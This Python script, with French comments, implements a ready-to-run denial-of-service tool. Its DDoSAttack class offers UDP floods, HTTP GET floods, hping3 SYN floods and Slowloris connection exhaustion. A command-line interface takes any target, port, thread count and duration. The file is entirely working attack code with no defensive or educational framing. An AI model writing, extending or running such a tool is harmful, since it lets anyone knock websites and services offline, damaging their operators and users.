import socket
import threading
import random
import requests
import time
import argparse
import subprocess


class DDoSAttack:
    def __init__(self, target, port, threads, duration):
        self.target = target
        self.port = port
        self.threads = threads
        self.duration = duration
        self.end_time = time.time() + duration

    def udp_flood(self):
        """Envoie un grand nombre de paquets UDP pour surcharger la cible."""
        client = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        bytes_data = random._urandom(1024)
        
        while time.time() < self.end_time:
            try:
                client.sendto(bytes_data, (self.target, self.port))
                print(f"[UDP Flood] Packet sent to {self.target}:{self.port}")
            except socket.error as e:
                print(f"[UDP Flood] Error: {e}")

    def http_flood(self):
        """Envoie un grand nombre de requêtes HTTP GET pour surcharger un serveur web."""
        while time.time() < self.end_time:
            try:
                response = requests.get(f"http://{self.target}")
                print(f"[HTTP Flood] Request sent to http://{self.target}, Response code: {response.status_code}")
            except requests.RequestException as e:
                print(f"[HTTP Flood] Error: {e}")

    def hping3_flood(self):
        """Utilise hping3 pour envoyer des paquets SYN massifs à la cible."""
        print(f"[hping3 Flood] Starting hping3 attack on {self.target}:{self.port}")
        try:
            while time.time() < self.end_time:
                subprocess.run(
                    [
                        "hping3",
                        "-S",  # SYN packets
                        "-p", str(self.port),  # Target port
                        "--flood",  # Send packets as fast as possible
                        self.target,
                    ],
                    stdout=subprocess.DEVNULL,  # Supprimer la sortie
                    stderr=subprocess.DEVNULL,
                )
                print(f"[hping3 Flood] Sent SYN packets to {self.target}:{self.port}")
        except FileNotFoundError:
            print("[hping3 Flood] Error: hping3 is not installed.")
        except Exception as e:
            print(f"[hping3 Flood] Error: {e}")

    def slowloris(self):
        """
        Slowloris Attack:
        Maintient des connexions HTTP ouvertes pour épuiser les ressources du serveur.
        """
        print(f"[Slowloris] Starting Slowloris attack on {self.target}:{self.port}")
        sockets = []
        try:
            while len(sockets) < self.threads and time.time() < self.end_time:
                try:
                    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                    s.settimeout(4)
                    s.connect((self.target, self.port))
                    s.send(f"GET /?{random.randint(0, 2000)} HTTP/1.1\r\n".encode("utf-8"))
                    s.send(f"Host: {self.target}\r\n".encode("utf-8"))
                    sockets.append(s)
                    print(f"[Slowloris] Socket {len(sockets)} connected to {self.target}:{self.port}")
                except socket.error:
                    print(f"[Slowloris] Failed to connect socket to {self.target}:{self.port}")
            
            while time.time() < self.end_time:
                print(f"[Slowloris] Sending headers to keep connections alive... Active sockets: {len(sockets)}")
                for s in list(sockets):
                    try:
                        s.send("X-a: {}\r\n".format(random.randint(1, 5000)).encode("utf-8"))
                    except socket.error:
                        sockets.remove(s)
                time.sleep(15)  # Attente entre les envois pour simuler une activité légitime

        except Exception as e:
            print(f"[Slowloris] Error: {e}")
        finally:
            for s in sockets:
                s.close()
            print("[Slowloris] Attack finished. All sockets closed.")

    def start_attack(self, attack_type):
        """Démarre l'attaque en fonction du type spécifié."""
        for _ in range(self.threads):
            if attack_type == "udp":
                thread = threading.Thread(target=self.udp_flood)
            elif attack_type == "http":
                thread = threading.Thread(target=self.http_flood)
            elif attack_type == "hping3":
                thread = threading.Thread(target=self.hping3_flood)
            elif attack_type == "slowloris":
                thread = threading.Thread(target=self.slowloris)
            else:
                print(f"[Error] Unknown attack type: {attack_type}")
                return
            thread.start()


if __name__ == "__main__":
    parser = argparse.ArgumentParser(description="DDoS Attack Script")
    parser.add_argument("target", type=str, help="Target IP or domain")
    parser.add_argument("port", type=int, help="Target port")
    parser.add_argument("threads", type=int, help="Number of threads")
    parser.add_argument("duration", type=int, help="Attack duration in seconds")
    parser.add_argument(
        "attack_type",
        type=str,
        choices=["udp", "http", "hping3", "slowloris"],
        help="Type of attack (udp/http/hping3/slowloris)",
    )
    
    args = parser.parse_args()

    ddos = DDoSAttack(args.target, args.port, args.threads, args.duration)
    ddos.start_attack(args.attack_type)
